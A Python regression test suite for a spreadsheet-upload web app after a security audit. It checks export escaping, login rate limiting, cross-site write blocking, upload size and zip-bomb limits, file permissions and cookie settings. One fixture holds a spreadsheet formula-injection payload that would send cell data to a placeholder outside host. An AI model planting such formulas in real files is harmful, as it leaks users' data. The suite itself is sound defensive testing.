"""Regression tests for the security audit of 2026-12-11."""

from __future__ import annotations

import io
import stat
from dataclasses import replace

from fastapi.testclient import TestClient
from openpyxl import Workbook, load_workbook
from sqlalchemy import text

from app import parser
from app.main import create_app

from conftest import API, login


def _workbook_with_text_formula() -> bytes:
    wb = Workbook()
    ws = wb.active
    ws.append(["Invoice No", "Note"])
    ws.append(["INV-1", "x"])
    ws.append(["INV-2", "ok"])
    ws["B2"].value = '=HYPERLINK("http://example.invalid/?"&A3,"open")'
    ws["B2"].data_type = "s"  # a text cell, as a hostile upload would contain
    buf = io.BytesIO()
    wb.save(buf)
    return buf.getvalue()


def _upload(client: TestClient, content: bytes, name="t.xlsx") -> int:
    r = client.post(f"{API}/files", files={"file": (name, content)})
    assert r.status_code == 201, r.text
    return r.json()["id"]


def test_export_never_turns_uploaded_text_into_formulas(admin):
    fid = _upload(admin, _workbook_with_text_formula())
    xlsx = admin.post(f"{API}/data/export", json={"file_ids": [fid], "format": "xlsx"}).content
    wb = load_workbook(io.BytesIO(xlsx))
    for ws in wb.worksheets:
        for row in ws.iter_rows():
            for cell in row:
                assert cell.data_type != "f", (ws.title, cell.coordinate, cell.value)
    detail = [c.value for row in wb["Detail"].iter_rows() for c in row]
    assert any(isinstance(v, str) and v.startswith("=HYPERLINK") for v in detail)  # kept, as text

    csv = admin.post(f"{API}/data/export", json={"file_ids": [fid], "format": "csv"}).content.decode("utf-8-sig")
    line = next(l for l in csv.splitlines() if "HYPERLINK" in l)
    assert "'=HYPERLINK" in line


def test_csv_keeps_plain_negative_numbers():
    from app.report import _csv_safe
    assert _csv_safe("-12.5") == "-12.5"
    assert _csv_safe("+66812345678") == "+66812345678"
    assert _csv_safe("@SUM(A1)") == "'@SUM(A1)"
    assert _csv_safe(-3) == -3


def test_outsider_failures_do_not_lock_out_the_real_user(settings):
    app = create_app(settings)
    attacker = TestClient(app, client=("198.51.100.7", 1000))
    for _ in range(5):
        assert login(attacker, password="wrongpass1").status_code == 401
    assert login(attacker).status_code == 429                      # attacker is blocked
    assert login(TestClient(app, client=("203.0.113.5", 1000))).status_code == 200  # real admin is not


def test_password_spraying_is_limited_per_ip(settings):
    app = create_app(settings)
    sprayer = TestClient(app, client=("198.51.100.8", 1000))
    for i in range(20):
        assert login(sprayer, username=f"user{i}", password="wrongpass1").status_code == 401
    assert login(sprayer).status_code == 429


def test_unknown_username_costs_a_password_check(client, monkeypatch):
    calls = []
    monkeypatch.setattr("app.routers.auth.burn_password_check", lambda pw: calls.append(pw))
    assert login(client, username="nobody", password="wrongpass1").status_code == 401
    assert calls == ["wrongpass1"]


def test_cross_site_writes_are_blocked(admin, sample_xlsx):
    files = {"file": ("s.xlsx", sample_xlsx)}
    for headers in ({"Sec-Fetch-Site": "same-site"}, {"Sec-Fetch-Site": "cross-site"},
                    {"Origin": "https://other.example.com"}):
        r = admin.post(f"{API}/files", files=files, headers=headers)
        assert r.status_code == 403, headers
    assert admin.post(f"{API}/auth/logout", headers={"Sec-Fetch-Site": "same-site"}).status_code == 403
    # same origin (browser) and plain clients still work
    assert admin.post(f"{API}/files", files=files, headers={"Sec-Fetch-Site": "same-origin"}).status_code == 201
    assert admin.post(f"{API}/files", files=files, headers={"Origin": "http://testserver"}).status_code == 201
    assert admin.get(f"{API}/files", headers={"Sec-Fetch-Site": "cross-site"}).status_code == 200  # reads untouched


def test_oversized_bodies_rejected_before_parsing(client, settings):
    big = b"x" * ((settings.max_upload_mb + 2) * 1024 * 1024)
    r = client.post(f"{API}/files", files={"file": ("big.xlsx", big)})  # not even signed in
    assert r.status_code == 413
    r = client.post(f"{API}/data/summary", content=b"{" + b" " * (3 * 1024 * 1024) + b"}",
                    headers={"content-type": "application/json"})
    assert r.status_code == 413


def test_api_docs_off_by_default(client, settings):
    assert client.get(f"{API}/docs").status_code == 404
    assert client.get(f"{API}/openapi.json").status_code == 404
    assert TestClient(create_app(replace(settings, api_docs=True))).get(f"{API}/openapi.json").status_code == 200


def test_database_and_uploads_are_owner_only(admin, settings, sample_xlsx):
    _upload(admin, sample_xlsx)
    mode = lambda p: stat.S_IMODE(p.stat().st_mode)  # noqa: E731
    assert mode(settings.data_dir) == 0o700
    assert mode(settings.upload_dir) == 0o700
    assert mode(settings.data_dir / "app.db") == 0o600
    assert all(mode(f) == 0o600 for f in settings.upload_dir.iterdir())


def test_existing_loose_permissions_are_tightened_on_start(settings, sample_xlsx):
    create_app(settings)
    db = settings.data_dir / "app.db"
    db.chmod(0o644)
    settings.data_dir.chmod(0o755)
    create_app(settings)
    assert stat.S_IMODE(db.stat().st_mode) == 0o600
    assert stat.S_IMODE(settings.data_dir.stat().st_mode) == 0o700


def test_secure_delete_is_on(client):
    with client.app.state.SessionLocal() as db:
        assert db.execute(text("PRAGMA secure_delete")).scalar() == 1


def test_zip_bomb_refused(admin, sample_xlsx, monkeypatch):
    monkeypatch.setattr(parser, "MAX_UNPACKED_BYTES", 1000)
    r = admin.post(f"{API}/files", files={"file": ("s.xlsx", sample_xlsx)})
    assert r.status_code == 422
    assert "too large" in r.json()["detail"]


def test_host_prefixed_cookie_on_its_own_https_host(settings, sample_xlsx):
    root = replace(settings, base_path="", cookie_secure=True)
    c = TestClient(create_app(root), base_url="https://testserver")
    r = c.post("/api/auth/login", json={"username": "admin", "password": "Admin12345"})
    cookie = r.headers["set-cookie"]
    assert cookie.startswith("__Host-yusen_session=") and "Path=/;" in cookie and "Secure" in cookie
    assert "Domain" not in cookie
    assert c.get("/api/auth/me").status_code == 200
    assert c.post("/api/auth/logout").status_code == 204
    assert c.get("/api/auth/me").status_code == 401
    # under a sub-path the plain name is kept (the prefix requires Path=/)
    assert replace(settings, cookie_secure=True).cookie_name == "yusen_session"
